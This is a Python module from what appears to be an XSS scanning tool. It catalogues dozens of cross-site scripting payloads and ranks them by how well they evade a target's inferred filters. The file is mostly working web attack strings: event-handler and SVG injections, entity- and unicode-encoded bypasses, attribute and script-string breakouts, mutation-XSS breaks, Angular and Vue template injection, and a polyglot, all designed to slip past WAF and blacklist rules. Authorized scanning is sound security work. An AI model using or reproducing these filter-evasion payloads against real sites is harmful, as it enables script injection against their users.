"""Filter-aware payload strategies.

Every payload carries the portable canary placeholder __M__ (payloads.canaryize
injects the per-scan token). `needs` lists tokens the payload requires to work;
`avoids` lists tokens/patterns it does not use, so a profile can prefer it.

S = strategy dict: name, context, payload, needs, avoids, note.
`payload` is emitted verbatim; only __M__ is substituted later.
"""

HTML_START_TAG = """<svg onload="alert('__M__')">"""

STRATEGIES = [
    # --- baseline ---------------------------------------------------------
    dict(name="svg-onload", context="html", needs=["<svg", "onload=", "alert("],
         avoids=[], payload="<svg onload=alert('__M__')>"),
    dict(name="img-onerror", context="html", needs=["<img", "onerror=", "alert("],
         avoids=[], payload="<img src=x onerror=alert('__M__')>"),
    dict(name="body-onload", context="html", needs=["onload=", "alert("],
         avoids=[], payload="<body onload=alert('__M__')>"),

    # --- nothing but JS identifiers filtered ------------------------------
    dict(name="svg-confirm", context="html", needs=["<svg", "onload=", "confirm("],
         avoids=["alert("], payload="<svg onload=confirm('__M__')>"),
    dict(name="svg-prompt", context="html", needs=["<svg", "onload=", "prompt("],
         avoids=["alert(", "confirm("], payload="<svg onload=prompt('__M__')>"),
    dict(name="svg-print", context="html", needs=["<svg", "onload=", "print("],
         avoids=["alert("], payload="<svg onload=print('__M__')>"),
    dict(name="svg-title-set", context="html", needs=["<svg", "onload="],
         avoids=["alert(", "("],
         payload="<svg onload=document.title='__M__'>"),
    dict(name="throw-onerror", context="html", needs=["<script", "alert"],
         avoids=["alert(", "("],
         payload="<script>onerror=alert;throw '__M__'</script>"),
    dict(name="parenless-backtick", context="html", needs=["<svg", "alert"],
         avoids=["alert(", "("],
         payload="<svg onload=alert`__M__`>"),

    # --- handler=call( pattern filtered (the Sakaya case) -----------------
    dict(name="set-attributeName-onload", context="html",
         needs=["<svg", "attributeName=", "to="],
         avoids=["onload=", "onload=confirm(", "confirm("],
         note="WAF rules on on*=func( do not match: the handler name is data",
         payload="<svg>x<set attributeName=onload to=confirm('__M__')>"),
    dict(name="set-attributeName-onload-spaced", context="html",
         needs=["<svg", "attributeName=", "to="],
         avoids=["onload=", "onload=confirm("],
         payload="<svg ><set attributeName =onload to =confirm('__M__')>"),
    dict(name="animate-href", context="html",
         needs=["<svg", "<a", "animate", "values="],
         avoids=["onload=", "alert("],
         note="needs a click; the browser oracle clicks canary links",
         payload="<svg><a><animate attributeName=href "
                 "values=javascript:confirm('__M__') /></a></svg>"),

    # --- event handler names filtered -------------------------------------
    dict(name="details-ontoggle", context="html", needs=["ontoggle", "alert("],
         avoids=["onload=", "onerror="], payload="<details open ontoggle=alert('__M__')>"),
    dict(name="input-autofocus", context="html",
         needs=["onfocus=", "alert("], avoids=["onload=", "onerror="],
         payload="<input autofocus onfocus=alert('__M__')>"),
    dict(name="entity-handler", context="html",
         needs=["<svg"], avoids=["onload=", "alert("],
         note="handler identifier entity-encoded; decoded by the HTML parser",
         payload="<svg onload=&#97;lert('__M__')>"),
    dict(name="js-unicode-handler", context="html",
         needs=["<svg", "onload="], avoids=["alert(", "alert"],
         payload="<svg onload=\\u0061lert('__M__')>"),
    dict(name="concat-handler", context="html",
         needs=["<svg", "onload="], avoids=["alert("],
         payload="<svg onload=window['ale'+'rt']('__M__')>"),
    dict(name="b64-handler", context="html",
         needs=["<svg", "onload="], avoids=["alert("],
         payload="<svg onload=eval(atob('__B64__'))>"),

    # --- <script / < filtered ---------------------------------------------
    dict(name="entity-lt-svg", context="html", needs=[], avoids=["<svg", "<script"],
         note="double-encoded angle brackets survive tag blacklists",
         payload="&#60;svg onload=confirm('__M__')&#62;"),
    dict(name="tab-separated-tag", context="html", needs=["<svg"], avoids=[],
         payload="<svg\tonload=confirm('__M__')>"),
    dict(name="slash-separated-tag", context="html", needs=["<svg"], avoids=[],
         payload="<svg/onload=confirm('__M__')>"),
    dict(name="mixed-case-tag", context="html", needs=[], avoids=["<svg", "<script"],
         payload="<sVg oNlOaD=confirm('__M__')>"),
    dict(name="fullwidth-tag", context="html", needs=[], avoids=["<svg"],
         payload="＜svg onload=confirm('__M__')＞"),

    # --- attribute contexts ----------------------------------------------
    dict(name="attr-dq-break", context="attr_dq", needs=["\""],
         avoids=["<script"], payload="\"><img src=x onerror=confirm('__M__')>"),
    dict(name="attr-dq-autofocus", context="attr_dq", needs=["\""],
         avoids=["onload=", "<script"],
         payload="\" autofocus onfocus=confirm('__M__') x=\""),
    dict(name="attr-sq-break", context="attr_sq", needs=["'"],
         avoids=["<script"], payload="'><svg onload=confirm('__M__')>"),
    dict(name="attr-uq-handler", context="attr_unquoted", needs=["onmouseover"],
         avoids=["<script"], payload=" onmouseover=confirm('__M__') "),

    # --- URL / navigation sinks (no event handler at all) -----------------
    dict(name="a-javascript", context="url", needs=["javascript:"],
         avoids=["onload=", "alert(", "<script"],
         note="needs a click; oracle clicks canary links",
         payload="<a href=javascript:confirm('__M__')>x</a>"),
    dict(name="js-colon-entity", context="url", needs=["<a"],
         avoids=["javascript:", "alert("],
         payload="<a href=javascript&colon;confirm('__M__')>x</a>"),
    dict(name="formaction", context="html", needs=["formaction"],
         avoids=["onload=", "alert("],
         payload="<form><button formaction=javascript:confirm('__M__')>x"),
    dict(name="meta-refresh", context="html", needs=["meta", "javascript:"],
         avoids=["onload=", "alert(", "<script"],
         payload="<meta http-equiv=refresh content=0;url=javascript:confirm('__M__')>"),
    dict(name="object-data", context="html", needs=["<object", "javascript:"],
         avoids=["onload=", "alert("], payload="<object data=javascript:confirm('__M__')>"),

    # --- srcdoc / data URIs (wrapped, encoded inner payload) --------------
    dict(name="iframe-srcdoc-encoded", context="html", needs=["<iframe", "srcdoc="],
         avoids=["onload=", "<script"],
         payload='<iframe srcdoc="&lt;img src=x onerror=confirm(&#39;__M__&#39;)&gt;">'),
    dict(name="iframe-srcdoc-script", context="html", needs=["<iframe", "srcdoc="],
         avoids=["onload="],
         payload='<iframe srcdoc="<script>confirm(\'__M__\')</script>">'),

    # --- RCDATA / comment / mXSS breaks -----------------------------------
    dict(name="rcdata-textarea", context="rcdata", needs=["</textarea>"],
         avoids=["alert("], payload="</textarea><img src=x onerror=confirm('__M__')>"),
    dict(name="rcdata-title", context="rcdata", needs=["</title>"],
         avoids=["alert("], payload="</title><svg onload=confirm('__M__')>"),
    dict(name="comment-break", context="comment", needs=["-->"],
         avoids=["alert("], payload="--><img src=x onerror=confirm('__M__')>"),
    dict(name="comment-broken-open", context="comment", needs=["<!--"],
         avoids=["alert("], payload="<!--><img src=x onerror=confirm('__M__')>"),
    dict(name="mxss-math-mglyph", context="mxss", needs=["<math", "<style", "<img"],
         avoids=["alert("],
         payload="<math><mtext><table><mglyph><style>"
                 "<img src=x onerror=confirm('__M__')>"),
    dict(name="noscript-break", context="mxss", needs=["<noscript"],
         avoids=["alert("],
         payload='<noscript><p title="</noscript><img src=x onerror=confirm(\'__M__\')>">'),
    dict(name="template-break", context="mxss", needs=["<template"],
         avoids=["alert("],
         payload="<template><img src=x onerror=confirm('__M__')></template>"),

    # --- script string contexts ------------------------------------------
    dict(name="script-sq-break", context="script_string", needs=["'"],
         avoids=[], payload="';confirm('__M__');//"),
    dict(name="script-dq-break", context="script_string", needs=['"'],
         avoids=[], payload='";confirm("__M__");//'),
    dict(name="script-template", context="script_string", needs=["${"],
         avoids=["alert("], payload="${confirm('__M__')}"),
    dict(name="script-close", context="script_string", needs=["</script"],
         avoids=["alert("], payload="</script><svg onload=confirm('__M__')>"),

    # --- client-side templates -------------------------------------------
    dict(name="csti-angular", context="csti", needs=["{{"],
         avoids=["alert(", "<script"],
         payload="{{constructor.constructor(\"confirm('__M__')\")()}}"),
    dict(name="csti-vue", context="csti", needs=["{{"],
         avoids=["alert(", "<script"],
         payload="{{_c.constructor(\"confirm('__M__')\")()}}"),

    # --- encoding layers (for filters that decode late) -------------------
    dict(name="url-encoded", context="encoding", needs=[], avoids=["<svg"],
         payload="%3Csvg%20onload%3Dconfirm('__M__')%3E"),
    dict(name="double-url-encoded", context="encoding", needs=[], avoids=["<svg"],
         payload="%253Csvg%2520onload%253Dconfirm('__M__')%253E"),
    dict(name="polyglot", context="polyglot", needs=[], avoids=[],
         payload="jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=confirm('__M__') )"
                 "//%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/"
                 "<sVg/oNloAd=confirm('__M__')//>\\x3e"),
]

_BY_CONTEXT = {}
for _s in STRATEGIES:
    _BY_CONTEXT.setdefault(_s["context"], []).append(_s)


def _rule_hits(payload, profile):
    rules = [r for r in (profile.get("blocked_rules") or []) if len(r) >= 2]
    return [r for r in rules if r in payload]


def rank(profile, context=None, limit=0):
    """Order strategies so filter-safe payloads come first.

    Score = 100 per inferred blocked rule contained in the payload
          +  50 per blocked individual token named in `needs`
          -  10 for payloads that avoid everything known to be filtered.
    Ties keep catalogue order (baseline first).
    """
    rules = profile.get("blocked_rules") or []
    blocked = set()
    tokens = {name: tok for name, tok in __import__("xf_filterinfer").TOKENS}
    for name in (profile.get("blocked") or {}):
        blocked.add(tokens.get(name, name))
    pool = _BY_CONTEXT.get(context, STRATEGIES) if context else STRATEGIES
    scored = []
    for idx, s in enumerate(pool):
        hits = _rule_hits(s["payload"], profile)
        need_hits = [n for n in s.get("needs", []) if n in blocked]
        score = 100 * len(hits) + 50 * len(need_hits)
        # Reward strategies that explicitly avoid the *longest* inferred rule:
        # "set-attributeName-onload" dodges "onload=confirm(" wholesale while
        # "svg-prompt" only dodges the shorter "alert(".
        avoid_bonus = max([len(r) for r in rules if r in (s.get("avoids") or [])]
                          or [0])
        score -= avoid_bonus
        if not hits and not need_hits:
            score -= 10
        scored.append((score, idx, s, hits))
    scored.sort(key=lambda x: (x[0], x[1]))
    out = [{"strategy": s["name"], "payload": s["payload"],
            "why": ("uses filtered rule %s" % ", ".join(hits) if hits
                    else "filter-safe"),
            "note": s.get("note", "")} for _, _, s, hits in scored]
    return out[:limit] if limit else out


def payloads(profile, context=None, limit=0):
    return [x["payload"] for x in rank(profile, context, limit)]
